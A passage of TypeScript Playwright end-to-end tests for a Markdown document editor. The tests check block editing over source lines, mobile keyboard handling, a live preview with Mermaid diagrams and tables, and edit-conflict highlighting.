      return { top, left, width: Math.max(...rs.map((r) => r.right)) - left, height: Math.max(...rs.map((r) => r.bottom)) - top };
    });
  // The lines from the first holding text to the first holding to.
  const between = async (page: Page, text: string, to = text) => {
    const all = await rows(page).allTextContents();
    const [a, b] = [all.findIndex((l) => l.includes(text)), all.findIndex((l) => l.includes(to))];
    return Array.from({ length: b - a + 1 }, (_, i) => rows(page).nth(a + i));
  };

  async function editableSource(page: Page) {
    const { doc, f } = await editable(page, SOURCE);
    await sourceView(page);
    return { doc, f };
  }

  test.describe('on a desktop', () => {
    test.skip(({ isMobile }) => isMobile, 'a phone’s is opened by its tap, below');

    test('a block opens over its lines, beside the numbers, the lines after keeping theirs, and closes back to them', async ({ page }) => {
      const { doc } = await editableSource(page);
      const lines = await between(page, 'The relay', 'Between');
      const top = (await boxes(lines[0])).top;
      const textLeft = await lines[0].evaluate((e) => {
        const r = document.createRange();
        r.selectNodeContents(e);
        return r.getBoundingClientRect().left;
      });

      await page.evaluate((offset) => window.docFrame.open(offset), SOURCE.indexOf('Between'));
      await expectField(doc.getByRole('textbox', { name: 'Paragraph, Markdown source' }), 'The relay forwards frames.\nBetween both.');
      await expect(fieldText(page)).toBeFocused();
      for (const l of lines) await expect(l).toBeHidden();
      const field = await boxes(editor(page));
      expect(Math.abs(field.top - top)).toBeLessThanOrEqual(1);
      expect(Math.abs(field.left - textLeft)).toBeLessThanOrEqual(1);
      expect(await editor(page).evaluate((e) => getComputedStyle(e).counterIncrement)).toBe('line 2');

      await editor(page).getByRole('button', { name: 'Cancel' }).click();
      await expect(editor(page)).toHaveCount(0);
      for (const l of lines) await expect(l).toBeVisible();
      expect((await boxes(lines[0])).top).toBe(top);
    });

    test('the block under the mouse is reported with the box of its lines, and a blank line between blocks as their gap, but one in a code block', async ({ page }) => {
      await editableSource(page);
      const last = async () => blockOf((await reported(page)).hovers.at(-1));
      const over = async (l: Locator) => {
        const box = (await page.locator('iframe.doc-frame').boundingBox())!;
        const b = await boxes(l);
        await page.mouse.move(box.x + b.left + 40, box.y + b.top + b.height / 2);
      };
      const cases: [string, string, string][] = [
        ['Between', 'The relay', 'Between'],
        ['- two', '- two', '- two'],
        ['more', '```', 'more'],
      ];
      for (const [at, from, to] of cases) {
        const lines = await between(page, at);
        await over(lines[0]);
        const block = await between(page, from, to);
        const rect = await boxes(rows(page).filter({ hasText: from }).first());
        const end = await boxes(block.at(-1)!);
        // The code block's closing fence is a line further.
        const closing = at === 'more' ? end.height : 0;
        await expect.poll(last).toEqual({ offset: SOURCE.indexOf(from), rect: await asReported(page, { ...rect, height: end.top + end.height + closing - rect.top }), source: SOURCE });
      }
      const gap = async () => (await reported(page)).hovers.at(-1)?.gap;
      const blank = await boxes(rows(page).nth(4));
      await over(rows(page).nth(4));
      await expect.poll(gap).toMatchObject({ offset: SOURCE.indexOf('- one') });
      expect((await gap())!.middle).toBeCloseTo(blank.top + blank.height / 2, 0);
      expect(await last()).toBeNull();
      await over(rows(page).filter({ hasText: 'more' }).locator('xpath=preceding-sibling::*[1]'));
      await expect.poll(last).toMatchObject({ offset: SOURCE.indexOf('```') });
      expect(await gap()).toBeNull();
    });

    test('Add here between top-level blocks opens an empty field on the blank line there', async ({ page }) => {
      const { doc } = await editableSource(page);
      const adds = doc.locator('.add-here');
      await expect(adds).toHaveCount(6);
      await adds.nth(2).getByRole('button').press('Enter');
      await expect(doc.getByRole('textbox', { name: 'New text, Markdown source' })).toBeFocused();
      expect((await reported(page)).adds).toEqual([SOURCE.indexOf('- one')]);
      const field = await boxes(editor(page));
      const [before, after] = [await boxes(rows(page).nth(3)), await boxes(rows(page).nth(4))];
      expect(field.top).toBeGreaterThanOrEqual(before.top + before.height - 1);
      expect(after.top).toBeGreaterThanOrEqual(field.top + field.height - 1);
    });

    test('E opens the block holding the caret, from its line’s indentation too, and nothing on a blank line', async ({ page }) => {
      const { f } = await editableSource(page);
      const caret = (row: number) => f.evaluate((i) => document.getSelection()!.setBaseAndExtent(document.querySelectorAll('.source-line')[i].firstChild!, 0, document.querySelectorAll('.source-line')[i].firstChild!, 0), row);
      await page.locator('iframe.doc-frame').focus();
      await caret(1);
      await page.keyboard.press('e');
      await caret((await rows(page).count()) - 1);
      await page.keyboard.press('e');
      await expect.poll(async () => (await reported(page)).editKeys).toEqual([SOURCE.indexOf('Last.')]);
    });

    test('a field on source that renders nothing stays, where that would be, as the view turns rendered', async ({ page }) => {
      const source = 'Text.\n\n[ref]: https://example.com\n\nLast.\n';
      const { doc } = await editable(page, source);
      await sourceView(page);
      await page.evaluate((offset) => window.docFrame.open(offset), source.indexOf('[ref]'));
      await page.evaluate(() => window.docFrame.view('rendered'));
      await expect(doc.locator('article > p')).toHaveCount(2);
      await expectField(fieldText(page), '[ref]: https://example.com');
      const [before, field, after] = [await boxes(doc.locator('article > p').first()), await boxes(editor(page)), await boxes(doc.locator('article > p').last())];
      expect(field.top).toBeGreaterThanOrEqual(before.top + before.height - 1);
      expect(after.top).toBeGreaterThanOrEqual(field.top + field.height - 1);
    });

    test('the field stays, with its text, caret and focus, as the view changes and as removed passages show', async ({ page }) => {
      const { doc } = await editable(page, SOURCE);
      await page.evaluate((offset) => window.docFrame.open(offset), SOURCE.indexOf('Between'));
      await typeInField(fieldText(page), 'Typed here.');
      const caret = () => fieldSelection(fieldText(page));
      await selectInField(fieldText(page), 2, 5);
      const kept = async () => {
        await expect(fieldText(page)).toBeFocused();
        await expectField(fieldText(page), 'Typed here.');
        expect(await caret()).toEqual([2, 5]);
      };

      await sourceView(page);
      await kept();
      await expect(rows(page).filter({ hasText: 'The relay' })).toBeHidden();
      await page.evaluate(() => window.docFrame.view('rendered'));
      await expect(doc.locator('h1')).toBeVisible();
      await kept();
      await expect(doc.locator('p', { hasText: 'The relay' })).toBeHidden();

      await sourceView(page);
      const next = `${SOURCE}\nAppended.\n`;
      const removed = [{ id: 'change-1', start: SOURCE.indexOf('- one'), end: SOURCE.indexOf('- one'), removed: 'Gone.\n' }];
      await page.evaluate(([s, r]) => window.docFrame.version(s, [], r), [next, removed] as const);
      await expect(doc.locator('.shit-removed')).toHaveText('Gone.');
      await kept();
      await expect(rows(page).filter({ hasText: 'The relay' })).toBeHidden();
      await expect(rows(page).filter({ hasText: 'Appended.' })).toBeVisible();
    });
  });

  test('on a phone, a tap on a line selects its block’s sentence, or a code block whole', async ({ page, isMobile }) => {
    test.skip(!isMobile, 'a desktop’s click selects nothing');
    const { f } = await editableSource(page);
    await page.evaluate(() => window.docFrame.tapSelects('sentence'));
    for (const [text, quote] of [
      ['Between', 'Between both.'],
      ['two', 'two'],
      ['more', '```\ncode\n\nmore\n```'],
    ]) {
      // A press ends the hold a tap has on its selection.
      await f.evaluate(() => {
        document.dispatchEvent(new PointerEvent('pointerdown'));
        document.getSelection()!.removeAllRanges();
      });
      await expect.poll(async () => (await reported(page)).selections.at(-1) ?? null).toBeNull();
      const { x, y } = await textAt(page, text);
      await page.touchscreen.tap(x, y);
      await expect.poll(async () => (await reported(page)).selections.at(-1)?.quote).toBe(quote);
    }
  });
});

test.describe('on a phone, the field a tap opens', () => {
  test.skip(({ isMobile }) => !isMobile, 'a desktop’s field is the one above');

  const KEYBOARD = 330;
  const paragraphs = Array.from({ length: 40 }, (_, i) => `Paragraph ${i + 1} starts. ${'It has words that fill a few lines. '.repeat(3)}It ends.`);
  const DOC = `${paragraphs.join('\n\n')}\n`;

  // Scrolls the page until the text is down px from the window's bottom.
  async function scrollTo(page: Page, text: string, fromBottom: number) {
    const { y } = await textAt(page, text);
    await page.evaluate((by) => window.scrollBy(0, by), y - (page.viewportSize()!.height - fromBottom));
    await expect.poll(async () => Math.round((await textAt(page, text)).y)).toBe(Math.round(page.viewportSize()!.height - fromBottom));
  }

  // Taps the text and opens the block of the sentence it selected, as the tap's Edit does.
  async function tapToEdit(page: Page, text: string) {
    await page.evaluate(() => window.docFrame.tapSelects('sentence'));
    const { x, y } = await textAt(page, text);
    await page.touchscreen.tap(x, y);
    await expect.poll(async () => (await reported(page)).selections.at(-1)?.quote).toContain(text);
    await page.evaluate(() => window.docFrame.open(window.docFrame.reported().selections.at(-1)!.start));
    await expect(fieldText(page)).toBeFocused();
  }

  async function keyboardOpens(page: Page) {
    const { width, height } = page.viewportSize()!;
    await page.setViewportSize({ width, height: height - KEYBOARD });
  }

  // The page's bar over the keyboard, holding Cancel and Save (frame-page.tsx).
  const BAR = 53;

  // How far the box goes past the window's top and the page's bar: 0 when all of it shows.
  async function cut(page: Page, box: () => Promise<{ y: number; height: number } | null>) {
    const b = (await box())!;
    return Math.max(0, -b.y, b.y + b.height - (page.viewportSize()!.height - BAR));
  }
  const field = (page: Page) => () => editor(page).boundingBox();

  test('holds the whole block in place, bare, the page’s bar holding its Cancel and Save', async ({ page }) => {
    const { doc } = await editable(page, DOC, true);
    const at = await topOf(doc.locator('p', { hasText: 'Paragraph 2 starts.' }));
    await tapToEdit(page, 'Paragraph 2');
    await expectField(doc.getByRole('textbox', { name: 'Paragraph, Markdown source' }), paragraphs[1]);
    expect(Math.abs((await topOf(editor(page))) - at)).toBeLessThanOrEqual(1);
    await expect(editor(page).locator('.doc-editor-strip')).toBeHidden();
    await expect(editor(page).getByRole('button')).toHaveCount(0);

    await page.keyboard.type(' Typed.');
    await page.evaluate(() => window.docFrame.save());
    await expect.poll(async () => (await reported(page)).sent).toEqual([`${paragraphs[1]} Typed.`]);
  });

  test('takes its strip’s Cancel and Save back as the page’s bar goes, and leaves them to it again as it comes', async ({ page }) => {
    await editable(page, DOC, true);
    await tapToEdit(page, 'Paragraph 2');
    await page.evaluate(() => window.docFrame.edits(true, false));
    await expect(editor(page).getByRole('button')).toHaveText(['Preview', 'Cancel', /^Save/]);
    await expect(editor(page).locator('.doc-editor-kind')).toBeVisible();
    await page.evaluate(() => window.docFrame.edits(true, true));
    await expect(editor(page).locator('.doc-editor-strip')).toBeHidden();
    await expect(fieldText(page)).toBeFocused();
  });

  test('shows a conflict’s Take theirs and Keep mine in its strip, of a touch size, without the block’s kind', async ({ page }) => {
    await editable(page, DOC, true);
    await tapToEdit(page, 'Paragraph 2');
    await page.evaluate(() => window.docFrame.conflict({ version: 3, now: [{ text: 'Theirs.' }], mine: 'Mine.' }, 'this passage changed.'));
    await expect(editor(page).getByRole('button')).toHaveText(['Take theirs', 'Keep mine']);
    for (const b of await editor(page).getByRole('button').all()) expect((await b.boundingBox())!.height).toBeGreaterThanOrEqual(44);
    await expect(editor(page).locator('.doc-editor-kind')).toBeHidden();
  });

  test('stays above the keyboard as it opens, and as the owner types', async ({ page }) => {
    await editable(page, DOC, true);
    await scrollTo(page, 'Paragraph 12', 150);
    await tapToEdit(page, 'Paragraph 12');
    await keyboardOpens(page);
    await expect.poll(() => cut(page, field(page))).toBe(0);

    const height = (await field(page)())!.height;
    for (let i = 0; i < 3; i++) {
      await page.keyboard.press('Enter');
      await page.keyboard.type('More.');
    }
    await expect.poll(async () => (await field(page)())!.height).toBeGreaterThan(height + 40);
    await expect.poll(() => cut(page, field(page))).toBe(0);
  });

  test('stays above the keyboard though the browser’s toolbar, showing first, left it out of view', async ({ page }) => {
    await editable(page, DOC, true);
    await scrollTo(page, 'Paragraph 12', BAR + 30);
    await tapToEdit(page, 'Paragraph 12');
    const { width, height } = page.viewportSize()!;
    await page.setViewportSize({ width, height: height - 60 });
    await settled(page);
    expect((await field(page)())!.y).toBeGreaterThan(height - 60 - BAR);

    await keyboardOpens(page);
    await expect.poll(() => cut(page, field(page))).toBe(0);
  });

  test('taller than what shows above the keyboard, keeps the line typed on in view, and the text’s end where it fits', async ({ page }) => {
    // Lines of the same length, so each wraps into as many rows.
    const lines = Array.from({ length: 40 }, (_, i) => `line ${String(i).padStart(2, '0')} ${'of a long block '.repeat(4)}`.trim());
    const source = `First.\n\n${lines.join('\n')}\n\nLast.\n`;
    await editable(page, source, true);
    await tapToEdit(page, 'line 02');
    await keyboardOpens(page);
    const { pad, row, rows } = await fieldText(page).evaluate((e, count) => {
      const s = getComputedStyle(e);
      const [pad, row] = [parseFloat(s.paddingTop), parseFloat(s.lineHeight)];
      return { pad, row, rows: Math.round((e.scrollHeight - 2 * pad) / row / count) };
    }, lines.length);
    expect(rows).toBeGreaterThan(1);
    // The first row a line wraps into.
    const line = (n: number) => async () => ({ y: (await fieldText(page).boundingBox())!.y + pad + n * rows * row, height: row });
    // The caret is at the text's end, which shows with the field's last edge.
    const end = async () => {
      const b = (await fieldText(page).boundingBox())!;
      return { y: b.y + b.height - 1, height: 1 };
    };
    await expect.poll(() => cut(page, end)).toBe(0);
    await expect.poll(() => cut(page, line(39))).toBe(0);

    const caretTo = (n: number) => selectInField(fieldText(page), lines.slice(0, n).join('\n').length + 8);
    for (const n of [20, 3, 30]) {
      await caretTo(n);
      await page.evaluate(() => window.scrollTo(0, 0));
      await page.keyboard.type('x');
      await page.keyboard.press('Backspace');
      await expect.poll(() => cut(page, line(n))).toBe(0);
    }
  });

  test('leaves the owner where they scrolled away to, and a window a little shorter moves nothing', async ({ page }) => {
    await editable(page, DOC, true);
    await scrollTo(page, 'Paragraph 12', BAR + 30);
    await tapToEdit(page, 'Paragraph 12');
    const scrolled = () => page.evaluate(() => window.scrollY);
    const { width, height } = page.viewportSize()!;
    const at = await scrolled();
    // As the browser's toolbar shows.
    await page.setViewportSize({ width, height: height - 60 });
    await settled(page);
    expect(await scrolled()).toBe(at);

    await page.evaluate(() => window.scrollTo(0, 0));
    await settled(page);
    await keyboardOpens(page);
    await settled(page);
    expect(await scrolled()).toBe(0);
  });
});

test.describe('the preview under the field', () => {
  const preview = (page: Page) => page.frameLocator('iframe.doc-frame').getByRole('region', { name: 'Preview' });
  const open = (page: Page, offset: number) => page.evaluate((offset) => window.docFrame.open(offset), offset);
  const previewOn = (page: Page, on = true) => page.evaluate((on) => window.docFrame.preview(on), on);

  test('Preview on the strip shows the rendered draft under the field as the owner types, the caret staying, and takes it away', async ({ page, isMobile }) => {
    test.skip(isMobile, 'a phone’s switch is in the page’s bar');
    const source = 'A paragraph.\n\nSee [the relay][r].\n\n[r]: https://example.com/relay\n';
    await editable(page, source);
    await open(page, source.indexOf('See'));
    const toggle = editor(page).getByRole('button', { name: 'Preview' });
    await expect(toggle).toHaveAttribute('aria-pressed', 'false');
    await expect(preview(page)).toHaveCount(0);

    await toggle.click();
    await expect(toggle).toHaveAttribute('aria-pressed', 'true');
    // With the doc's definitions.
    await expect(preview(page).getByRole('link', { name: 'the relay' })).toBeVisible();
    await expect(fieldText(page)).toBeFocused();
    const field = (await editor(page).boundingBox())!;
    expect((await preview(page).boundingBox())!.y).toBeGreaterThanOrEqual(field.y + field.height - 1);
    await page.keyboard.press('End');
    await page.keyboard.type(' It is **small**.');
    await expect(preview(page).locator('strong')).toHaveText('small');

    await toggle.click();
    await expect(preview(page)).toHaveCount(0);
    await expect(editor(page)).toHaveCount(1);
  });

  test('the preview reads frontmatter only in the draft at the doc’s start, ahead of the doc’s definitions', async ({ page }) => {
    const source = '---\ntitle: Sessions\n---\n\nSee [the relay][r].\n\n[r]: https://example.com/relay\n';
    await editable(page, source);
    await previewOn(page);
    await open(page, 0);
    await expectField(fieldText(page), '---\ntitle: Sessions\n---');
    await expect(preview(page).locator('.frontmatter dd')).toHaveText('Sessions');
    await expect(preview(page).locator('.frontmatter dd')).toBeVisible();
    await typeInField(fieldText(page), '---\ntitle: Relays\n---');
    await expect(preview(page).locator('.frontmatter dd')).toHaveText('Relays');
    await expect(preview(page).locator('hr')).toHaveCount(0);

    // Without definitions, which would come before the draft.
    const plain = 'Text.\n\n```\ncode\n```\n';
    await editable(page, plain);
    await previewOn(page);
    await open(page, plain.indexOf('code'));
    await typeInField(fieldText(page), '---\ntitle: Relays\n---');
    await expect(preview(page).locator('hr')).toHaveCount(1);
    await expect(preview(page).locator('.frontmatter')).toHaveCount(0);
  });

  test('highlights after the block move with their text as the preview shows, and those inside hide until it closes', async ({ page }) => {
    const source = 'The edited paragraph.\n\nThe one after it.\n';
    await loadBundle(page, code);
    const doc = await show(page, source, [
      { id: 't1', seed: '1', kind: 'thread', start: 4, end: 10 },
      { id: 't2', seed: '2', kind: 'thread', start: source.indexOf('after'), end: source.indexOf('after') + 5 },
    ]);
    await page.evaluate(() => window.docFrame.edits(true));
    await previewOn(page);
    const strokes = doc.locator('.strokes svg.marker');
    await expect(strokes).toHaveCount(2);
    const after = doc.locator('p', { hasText: 'after it' });
    // Looked up and read in one task: a redraw replaces the strokes, so one found before it has no box after.
    const gap = () =>
      after.evaluate((p) => Math.round(document.querySelector('.strokes svg.marker')!.getBoundingClientRect().top - p.getBoundingClientRect().top));
    const before = await topOf(after);

    await open(page, 0);
    await expect(preview(page)).toContainText('The edited paragraph.');
    await expect(strokes).toHaveCount(1);
    expect(await topOf(after)).toBeGreaterThan(before);
    await expect.poll(gap).toBeLessThan(10);
    expect(await gap()).toBeGreaterThan(-10);

    await page.evaluate(() => window.docFrame.edits(false));
    await expect(preview(page)).toHaveCount(0);
    await expect(strokes).toHaveCount(2);
  });

  test('a diagram redraws as its source changes, and one that doesn’t draw shows its error without Send to agent, and no render problem', async ({ page }) => {
    const source = 'Intro.\n\n```mermaid\ngraph LR\n  A[Browser] --> B[Relay]\n```\n';
    await editable(page, source);
    await previewOn(page);
    await open(page, source.indexOf('```'));
    const drawing = preview(page).locator('.mermaid-diagram svg');
    await expect(drawing).toContainText('Browser');

    await typeInField(fieldText(page), '```mermaid\ngraph LR\n  A[Browser] --> C[Instance]\n```');
    await expect(drawing).toContainText('Instance');
    await expect(drawing).toHaveCount(1);

    await typeInField(fieldText(page), '```mermaid\ngraph LR\n  A[Browser] -->\n```');
    await expect(preview(page).locator('.render-error')).toBeVisible();
    await expect(drawing).toHaveCount(0);
    await expect(preview(page)).toContainText('A[Browser] -->');
    // A version arriving reports what failed to draw again, without the draft.
    await page.evaluate((s) => window.docFrame.version(s), `${source}\nOutro.\n`);
    await expect(page.frameLocator('iframe.doc-frame').locator('p', { hasText: 'Outro.' })).toBeVisible();
    await settled(page);
    await expect(preview(page).locator('.render-error')).toBeVisible();
    await expect(preview(page).getByRole('button')).toHaveCount(0);
    expect((await reported(page)).failed).toEqual([]);
  });

  const PARAGRAPHS = Array.from({ length: 30 }, (_, i) => `Paragraph ${i + 1}: ${'words that fill a few lines of the doc '.repeat(4)}`);
  const LONG = 'words that make the draft a tall one '.repeat(30);
  // Where the text is in the window.
  const at = async (page: Page, text: string) => Math.round((await textAt(page, text)).y);

  // Scrolls until what box finds ends px below the window's top.
  async function scrollPast(page: Page, box: Locator, px: number) {
    const { y, height } = (await box.boundingBox())!;
    await page.evaluate((by) => window.scrollBy(0, by), y + height - px);
    await settled(page);
  }

  test('the doc the owner reads below the field stays put as the preview comes and goes above it', async ({ page }) => {
    const source = `${[...PARAGRAPHS.slice(0, 2), LONG, ...PARAGRAPHS.slice(2)].join('\n\n')}\n`;
    await editable(page, source);
    await open(page, source.indexOf(LONG));
    await expect(fieldText(page)).toBeFocused();
    await scrollPast(page, editor(page), -100);
    const read = await at(page, 'Paragraph 5:');

    await previewOn(page);
    await expect(preview(page)).toContainText('tall one');
    await settled(page);
    expect(Math.abs((await at(page, 'Paragraph 5:')) - read)).toBeLessThanOrEqual(1);

    await previewOn(page, false);
    await expect(preview(page)).toHaveCount(0);
    await settled(page);
    expect(Math.abs((await at(page, 'Paragraph 5:')) - read)).toBeLessThanOrEqual(1);
  });

  test('a table the view’s top is inside opens with Preview on without scrolling the page', async ({ page }) => {
    const table = `| n |\n| - |\n${Array.from({ length: 40 }, (_, i) => `| row ${i + 1} |`).join('\n')}`;
    const source = `${[...PARAGRAPHS.slice(0, 10), table, ...PARAGRAPHS.slice(10)].join('\n\n')}\n`;
    const { doc } = await editable(page, source);
    await previewOn(page);
    await page.evaluate((by) => window.scrollBy(0, by), (await doc.locator('table').boundingBox())!.y + 100);
    await settled(page);
    const read = await page.evaluate(() => window.scrollY);

    await open(page, source.indexOf(table));
    await expect(preview(page)).toContainText('row 40');
    await settled(page);
    expect(Math.abs((await page.evaluate(() => window.scrollY)) - read)).toBeLessThanOrEqual(1);
  });

  test('a version’s glow passes the preview by, and a click in it is none on the doc or its highlights', async ({ page }) => {
    const source = 'The one before.\n\nThe edited paragraph.\n';
    await loadBundle(page, code);
    const doc = await show(page, source, [{ id: 't1', seed: '1', kind: 'thread', start: 0, end: source.length - 1 }]);
    await page.evaluate(() => window.docFrame.edits(true));
    await previewOn(page);
    await open(page, source.indexOf('The edited'));
    await expect(preview(page)).toContainText('The edited paragraph.');

    await preview(page).getByText('The edited paragraph.').click();
    await settled(page);
    expect(await reported(page)).toMatchObject({ docClicks: 0, highlightClicks: [] });

    // Recorded as it happens: a glow ends by itself, which a later look would take for none.
    await preview(page).evaluate((box) =>
      new MutationObserver(() => box.querySelector('.shit-flash') && box.setAttribute('data-glowed', '')).observe(box, {
        subtree: true,
        attributeFilter: ['class'],
      }),
    );
    const next = `${source}\nOutro.\n`;
    await page.evaluate((s) => window.docFrame.version(s, undefined, undefined, [{ start: 0, end: s.length }]), next);
    await expect(doc.locator('p.shit-flash', { hasText: 'Outro.' })).toBeVisible();
    await expect(preview(page)).not.toHaveAttribute('data-glowed');
  });

  test('the mouse points at no highlight over a block’s controls, the field or its preview', async ({ page, isMobile }) => {
    test.skip(isMobile, 'touch points at nothing');
    const source = 'The one before.\n\n```mermaid\ngraph TD; A-->B\n```\n\nThe edited paragraph.\n';
    await loadBundle(page, code);
    const doc = await show(page, source, [{ id: 't1', seed: '1', kind: 'thread', start: 0, end: source.length - 1, opens: true }]);
    await firstDrawn(page);
    await page.evaluate(() => window.docFrame.edits(true));
    await previewOn(page);
    await open(page, source.indexOf('The edited'));
    await expect(preview(page)).toContainText('The edited paragraph.');
    await settled(page);
    const last = async () => (await reported(page)).pointed.at(-1);
    for (const over of [doc.getByRole('button', { name: 'Full screen' }), fieldText(page), preview(page).getByText('The edited paragraph.')]) {
      await doc.getByText('The one before.').first().hover({ position: { x: 20, y: 10 } });
      await expect.poll(last).toBe('t1');
      await over.hover();
      await expect.poll(last).toBeNull();
    }
  });

  test('a draft’s diagram drawn late doesn’t replace a newer draft', async ({ page }) => {
    let release!: () => void;
    const held = new Promise<void>((resolve) => (release = resolve));
    await page.route(/\/mermaid\.core[^/]*\.js$/, async (route) => {
      await held;
      await route.continue();
    });
    const asked = page.waitForRequest(/\/mermaid\.core/);
    const { doc } = await editable(page, 'Intro.\n');
    await previewOn(page);
    await open(page, 0);
    await typeInField(fieldText(page), '```mermaid\ngraph LR\n  A --> B\n```');
    await asked;
    await typeInField(fieldText(page), 'A newer draft.');
    await expect(preview(page)).toContainText('A newer draft.');

    release();
    // The doc's own diagram draws after the draft's, which asked Mermaid first.
    await page.evaluate((s) => window.docFrame.version(s), 'Intro.\n\n```mermaid\ngraph LR\n  C[Instance] --> D\n```\n');
    await expect(doc.locator('.mermaid-diagram svg', { hasText: 'Instance' })).toBeVisible();
    await expect(preview(page)).toContainText('A newer draft.');
    await expect(preview(page).locator('.mermaid-diagram')).toHaveCount(0);
  });

  test('with the view’s top in the preview of a list item, what follows stays put as the preview shrinks', async ({ page, isMobile }) => {
    test.skip(isMobile, 'a phone scrolls to the field its owner types in');
    const source = `- ${LONG}\n- the next item\n\n${PARAGRAPHS.join('\n\n')}\n`;
    await editable(page, source);
    await previewOn(page);
    await open(page, 0);
    await expect(preview(page)).toContainText('tall one');
    await scrollPast(page, preview(page), 30);
    const read = await at(page, 'the next item');

    // As a draft arriving late would: nothing the owner scrolls to.
    await typeInField(fieldText(page), '- short', { inPlace: true });
    await expect(preview(page)).toContainText('short');
    await settled(page);
    expect(Math.abs((await at(page, 'the next item')) - read)).toBeLessThanOrEqual(1);
  });
});

test('an edit conflict’s passage is hatched over its strokes, and a comment’s isn’t', async ({ page }) => {
  await loadBundle(page, code);
  const source = 'A conflict here.\n\nA comment here.\n';
  await show(page, source, [
    { id: 't1', seed: '1', kind: 'thread', start: 0, end: 16, conflict: true },
    { id: 't2', seed: '2', kind: 'thread', start: 18, end: 33 },
  ]);
  const f = page.frameLocator('iframe.doc-frame');
  await expect(f.locator('.strokes rect.hatch')).toHaveCount(1);
  await expect(f.locator('.strokes svg.marker')).toHaveCount(2);
  // A redraw replaces the rect, so the assertion has to look it up again.
  await expect(f.locator('.strokes rect.hatch')).toHaveCSS('fill', /shit-hatch/);
});

// A block the page decided is edited as it reads: the rendered editor, in
// the doc's own elements, where the block was.
test.describe('a block edited as it reads', () => {
  const WRAPPED = `The relay forwards frames between instances and browsers, ${'and keeps nothing of what it forwards, '.repeat(4)}which is all.`;
  const QUOTE = `> Each instance registers with its id, ${'which the relay checks, '.repeat(8)}and *nothing* else.`;
  const NESTED = `  - nested, ${'an item that wraps in its list, '.repeat(8)}at its indent`;
  const TABLE = '| a |\n| - |\n| b |';
  const SOURCE = `# Relay\n\n${WRAPPED}\n\n## Instances\n\n${QUOTE}\n\n- one\n- two\n${NESTED}\n\n${TABLE}\n\nThe end.\n`;
  const rich = (page: Page) => editor(page).locator('.doc-editor-rich-text');
  // The doc's own element, not the editor's.
  const ofDoc = (doc: FrameLocator, selector: string, hasText?: string) => doc.locator(`${selector}:not(.doc-editor, .doc-editor *)`, { hasText });

  async function openRendered(page: Page, source: string, text: string) {
    await page.evaluate((offset) => window.docFrame.open(offset, false, true), source.indexOf(text));
    await expect(rich(page)).toBeFocused();
  }

  // Each word l shows, and where it is drawn.
  const words = (l: Locator) =>
    l.evaluate((root) => {
      const out: { word: string; x: number; y: number }[] = [];
      const walker = document.createTreeWalker(root, NodeFilter.SHOW_TEXT);
      for (let n = walker.nextNode(); n; n = walker.nextNode()) {
        for (const m of n.textContent!.matchAll(/\S+/g)) {
          const r = document.createRange();
          r.setStart(n, m.index);
          r.setEnd(n, m.index + m[0].length);
          const b = r.getBoundingClientRect();
          out.push({ word: m[0], x: b.left, y: b.top });
        }
      }
      return out;
    });

  function samePlaces(after: Awaited<ReturnType<typeof words>>, before: Awaited<ReturnType<typeof words>>, wrapped: boolean) {
    expect(after.map((w) => w.word)).toEqual(before.map((w) => w.word));
    expect(new Set(before.map((w) => Math.round(w.y))).size > 1).toBe(wrapped);
    for (const [i, w] of after.entries()) {
      expect(Math.abs(w.x - before[i].x), w.word).toBeLessThanOrEqual(0.5);
      expect(Math.abs(w.y - before[i].y), w.word).toBeLessThanOrEqual(0.5);
    }
  }

  test('a paragraph, a heading, a quote and a nested list item open as they read, each word where it was and nothing above moving, with no preview', async ({ page, isMobile }) => {
    const { doc } = await editable(page, SOURCE, isMobile);
    // The browser remembers Preview on: the blocks that open as source show it.
    await page.evaluate(() => window.docFrame.preview(true));
    const heading = doc.locator('h1');
    const top = await topOf(heading);
    const blocks = [
      ['Paragraph', ofDoc(doc, 'p', 'forwards frames'), 'The relay forwards'],
      ['Heading', ofDoc(doc, 'h2'), '## Instances'],
      ['Quote', ofDoc(doc, 'blockquote'), '> Each'],
      ['List item', ofDoc(doc, 'li li'), '  - nested'],
    ] as const;
    for (const [name, block, text] of blocks) {
      const before = await words(block);
      await openRendered(page, SOURCE, text);
      await expect(block).toBeHidden();
      await expect(doc.getByRole('textbox', { name, exact: true })).toHaveAttribute('aria-multiline', 'true');
      samePlaces(await words(rich(page)), before, name !== 'Heading');
      expect(await topOf(heading)).toBe(top);
      await expect(doc.getByRole('region', { name: 'Preview' })).toHaveCount(0);
      if (isMobile) await expect(editor(page).locator('.doc-editor-strip')).toBeHidden();
      else {
        await expect(editor(page).locator('.doc-editor-kind')).toHaveText(name);
        await expect(editor(page).getByRole('button')).toHaveText(['Cancel', 'SaveCtrl+↵']);
      }
      await page.keyboard.press('Escape');
      await expect(editor(page)).toHaveCount(0);
    }

    // A table opens as its source, with its preview.
    await page.evaluate((offset) => window.docFrame.open(offset), SOURCE.indexOf(TABLE));
    await expectField(doc.getByRole('textbox', { name: 'Table, Markdown source' }), TABLE);
    await expect(doc.getByRole('region', { name: 'Preview' }).locator('table')).toBeVisible();
  });

  // The editor's outline's box, with the ring's 2px outside it, and the frame's, the text's and its list's edges.
  const outline = (page: Page) =>
    editor(page)
      .locator('.doc-editor-rich')
      .evaluate((e) => {
        const s = getComputedStyle(e, '::after');
        const colour = (value: string) => {
          const probe = document.body.appendChild(document.createElement('i'));
          probe.style.color = value;
          const c = getComputedStyle(probe).color;
          probe.remove();
          return c;
        };
        const box = e.getBoundingClientRect();
        const text = document.createRange();
        text.selectNodeContents(e.querySelector('.doc-editor-rich-text')!);
        const t = text.getBoundingClientRect();
        const list = e.closest('li')?.parentElement?.getBoundingClientRect();
        return {
          border: [s.borderTopWidth, s.borderRightWidth, s.borderBottomWidth, s.borderLeftWidth, s.borderTopStyle, s.borderLeftStyle].join(' '),
          ink: s.borderTopColor === colour('var(--ink)') && s.borderLeftColor === s.borderTopColor,
          radius: s.borderTopLeftRadius,
          ring: s.boxShadow === 'none' ? 'none' : s.boxShadow === `${colour('var(--marker)')} 0px 0px 0px 2px` ? 'marker' : s.boxShadow,
          left: box.left + parseFloat(s.left),
          right: box.right - parseFloat(s.right),
          top: box.top + parseFloat(s.top),
          bottom: box.bottom - parseFloat(s.bottom),
          text: { left: t.left, right: t.right, top: t.top, bottom: t.bottom },
          list: list?.left,
          frame: document.documentElement.clientWidth,
        };
      });

  // Outlined all around the text and a list item's marker, in the gutter, ringed while focused.
  function outlinedAround(o: Awaited<ReturnType<typeof outline>>) {
    expect(o).toMatchObject({ border: '1px 1px 1px 1px solid solid', ink: true, radius: '8px', ring: 'marker' });
    expect(o.left).toBeLessThan(o.text.left);
    expect(o.right).toBeGreaterThan(o.text.right);
